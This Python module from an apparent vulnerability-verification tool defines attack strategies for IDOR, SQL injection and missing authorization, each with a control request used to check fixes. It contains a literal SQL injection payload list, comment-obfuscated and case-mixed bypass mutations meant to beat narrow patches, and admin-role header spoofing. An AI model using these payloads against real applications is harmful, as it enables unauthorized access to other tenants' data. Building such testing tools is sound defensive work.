"""Attack strategies. Each class knows one bug class: where it applies, what to send, how to mutate a working
exploit into bypass variants, and what the legitimate version of the request looks like."""

import re
from abc import ABC, abstractmethod
from collections.abc import Iterator
from dataclasses import dataclass
from typing import ClassVar

from sparring.domain.manifest import Manifest
from sparring.domain.model import AttackRequest, ControlProbe, Hypothesis, Proof, Route, World

ATTACKER = "attacker"
VICTIM = "victim"
ANONYMOUS = "anonymous"


@dataclass(frozen=True)
class AttackContext:
    world: World
    manifest: Manifest


def fill(path: str, values: dict[str, str]) -> str:
    return re.sub(r"{(\w+)(?::\w+)?}", lambda m: values.get(m.group(1), "1"), path)


class AttackStrategy(ABC):
    name: ClassVar[str]
    cwe: ClassVar[str]
    title: ClassVar[str]
    severity: ClassVar[str] = "high"
    lead_rules: ClassVar[frozenset[str]] = frozenset()
    wanted: ClassVar[int] = 1

    @abstractmethod
    def targets(self, route: Route, manifest: Manifest) -> list[str | None]:
        """Parameters of the route this strategy can attack. An empty list means it does not apply."""

    @abstractmethod
    def payloads(self, hypothesis: Hypothesis, ctx: AttackContext) -> Iterator[AttackRequest]:
        """Deterministic payload library, tried in order."""

    @abstractmethod
    def variants(
        self, hypothesis: Hypothesis, exploit: AttackRequest, confirmed: list[AttackRequest], ctx: AttackContext
    ) -> list[AttackRequest]:
        """Bypass variants of a working exploit, meant to beat a patch that only blocks the exact payload."""

    @abstractmethod
    def control(self, hypothesis: Hypothesis, exploit: AttackRequest, proof: Proof, ctx: AttackContext) -> ControlProbe:
        """The legitimate request that must keep working after the fix."""


class IdorStrategy(AttackStrategy):
    name = "idor"
    cwe = "CWE-639"
    title = "Broken object level authorization (IDOR)"
    lead_rules = frozenset({"missing-tenant-scope"})
    wanted = 3
    max_id = 20

    def targets(self, route: Route, manifest: Manifest) -> list[str | None]:
        if route.method != "GET":
            return []
        return [p.name for p in route.params if p.location == "path" and (p.type == "int" or p.name.endswith("id"))]

    def payloads(self, hypothesis: Hypothesis, ctx: AttackContext) -> Iterator[AttackRequest]:
        for object_id in range(1, self.max_id + 1):
            yield self._request(hypothesis, str(object_id), ATTACKER)

    def variants(
        self, hypothesis: Hypothesis, exploit: AttackRequest, confirmed: list[AttackRequest], ctx: AttackContext
    ) -> list[AttackRequest]:
        ids = [self._object_id(hypothesis, c) for c in confirmed]
        found = [self._request(hypothesis, i, ATTACKER, "variant") for i in ids[1:]]
        padded = [self._request(hypothesis, pad + ids[0], ATTACKER, "variant") for pad in ("0", "00")]
        return found + padded

    def control(self, hypothesis: Hypothesis, exploit: AttackRequest, proof: Proof, ctx: AttackContext) -> ControlProbe:
        owner = _owner_of(proof.leaked[0], ctx.world) if proof.leaked else None
        member = ctx.world.member_of(owner) if owner else VICTIM
        request = exploit.model_copy(update={"identity": member, "source": "control"})
        return ControlProbe(request=request, expect_canary_of=owner)

    def _request(self, hypothesis: Hypothesis, object_id: str, identity: str, source: str = "library") -> AttackRequest:
        path = fill(hypothesis.route.path, {hypothesis.param: object_id})
        return AttackRequest(method="GET", path=path, identity=identity, source=source)

    def _object_id(self, hypothesis: Hypothesis, request: AttackRequest) -> str:
        segments = hypothesis.route.path.split("/")
        index = next(i for i, s in enumerate(segments) if s.startswith("{" + hypothesis.param))
        return request.path.split("/")[index]


class SqlInjectionStrategy(AttackStrategy):
    name = "sqli"
    cwe = "CWE-89"
    title = "SQL injection"
    lead_rules = frozenset({"sql-string-build"})
    library = (
        "' OR '1'='1",
        "%' OR 1=1 --",
        "' OR 1=1 --",
        '" OR "1"="1',
        "1 OR 1=1",
    )

    def targets(self, route: Route, manifest: Manifest) -> list[str | None]:
        if route.method not in ("GET", "DELETE"):
            return []
        return [p.name for p in route.params if p.location == "query" and p.type == "str"]

    def payloads(self, hypothesis: Hypothesis, ctx: AttackContext) -> Iterator[AttackRequest]:
        for payload in self.library:
            yield self._request(hypothesis, payload, "library")

    def variants(
        self, hypothesis: Hypothesis, exploit: AttackRequest, confirmed: list[AttackRequest], ctx: AttackContext
    ) -> list[AttackRequest]:
        payload = exploit.query.get(hypothesis.param, "")
        quote = next((q for q in ("'", '"') if q in payload), "")
        if not quote:
            mutations = ["1/**/OR/**/1=1", "1 oR 2>1", "-1 OR 1", "1 OR TRUE"]
        else:
            prefix = payload[: payload.index(quote) + 1]
            inner = prefix[:-1]
            mutations = [
                f"{prefix}/**/OR/**/{quote}{inner}{quote}={quote}",
                f"{prefix}/**/OR/**/1=1/**/--",
                f"{prefix} oR 1=1 --",
                f"{prefix} OR {quote}a{quote}={quote}a{quote} --",
            ]
        return [self._request(hypothesis, m, "variant") for m in mutations]

    def control(self, hypothesis: Hypothesis, exploit: AttackRequest, proof: Proof, ctx: AttackContext) -> ControlProbe:
        request = self._request(hypothesis, "", "control")
        return ControlProbe(request=request, expect_canary_of=ctx.world.tenant_of(ATTACKER))

    def _request(self, hypothesis: Hypothesis, value: str, source: str) -> AttackRequest:
        route = hypothesis.route
        return AttackRequest(
            method=route.method,
            path=fill(route.path, {}),
            identity=ATTACKER,
            query={hypothesis.param: value},
            source=source,
        )


class MissingAuthorizationStrategy(AttackStrategy):
    name = "missing-authz"
    cwe = "CWE-862"
    title = "Missing function level authorization"
    lead_rules = frozenset({"missing-authz"})

    def targets(self, route: Route, manifest: Manifest) -> list[str | None]:
        return [None] if route.method == "GET" and manifest.protected_by(route.path) else []

    def payloads(self, hypothesis: Hypothesis, ctx: AttackContext) -> Iterator[AttackRequest]:
        path = fill(hypothesis.route.path, {})
        for identity in (ATTACKER, ANONYMOUS):
            yield AttackRequest(method="GET", path=path, identity=identity)

    def variants(
        self, hypothesis: Hypothesis, exploit: AttackRequest, confirmed: list[AttackRequest], ctx: AttackContext
    ) -> list[AttackRequest]:
        path = exploit.path
        return [
            AttackRequest(method="GET", path=path, identity=VICTIM, source="variant"),
            AttackRequest(method="GET", path=path, identity=ATTACKER, headers={"X-Role": "admin"}, source="variant"),
            AttackRequest(method="GET", path=path, identity=ATTACKER, query={"role": "admin"}, source="variant"),
            AttackRequest(method="GET", path=path, identity=ANONYMOUS, source="variant"),
        ]

    def control(self, hypothesis: Hypothesis, exploit: AttackRequest, proof: Proof, ctx: AttackContext) -> ControlProbe:
        rule = ctx.manifest.protected_by(hypothesis.route.path)
        allowed = [ctx.world.with_role(role) for role in rule.roles] if rule else []
        identity = next((name for name in allowed if name), ATTACKER)
        request = exploit.model_copy(update={"identity": identity, "headers": {}, "query": {}, "source": "control"})
        return ControlProbe(request=request)


def _owner_of(token: str, world: World) -> str | None:
    return next((tenant for tenant, tokens in world.canaries.items() if token in tokens), None)


class StrategyRegistry:
    """Open for extension: a new bug class is a new registered strategy, and nothing else changes."""

    def __init__(self, strategies: list[AttackStrategy] | None = None):
        self._strategies: dict[str, AttackStrategy] = {}
        for strategy in strategies or []:
            self.register(strategy)

    def register(self, strategy: AttackStrategy) -> None:
        self._strategies[strategy.name] = strategy

    def get(self, name: str) -> AttackStrategy:
        return self._strategies[name]

    def all(self) -> list[AttackStrategy]:
        return list(self._strategies.values())


def default_strategies() -> StrategyRegistry:
    return StrategyRegistry([IdorStrategy(), SqlInjectionStrategy(), MissingAuthorizationStrategy()])
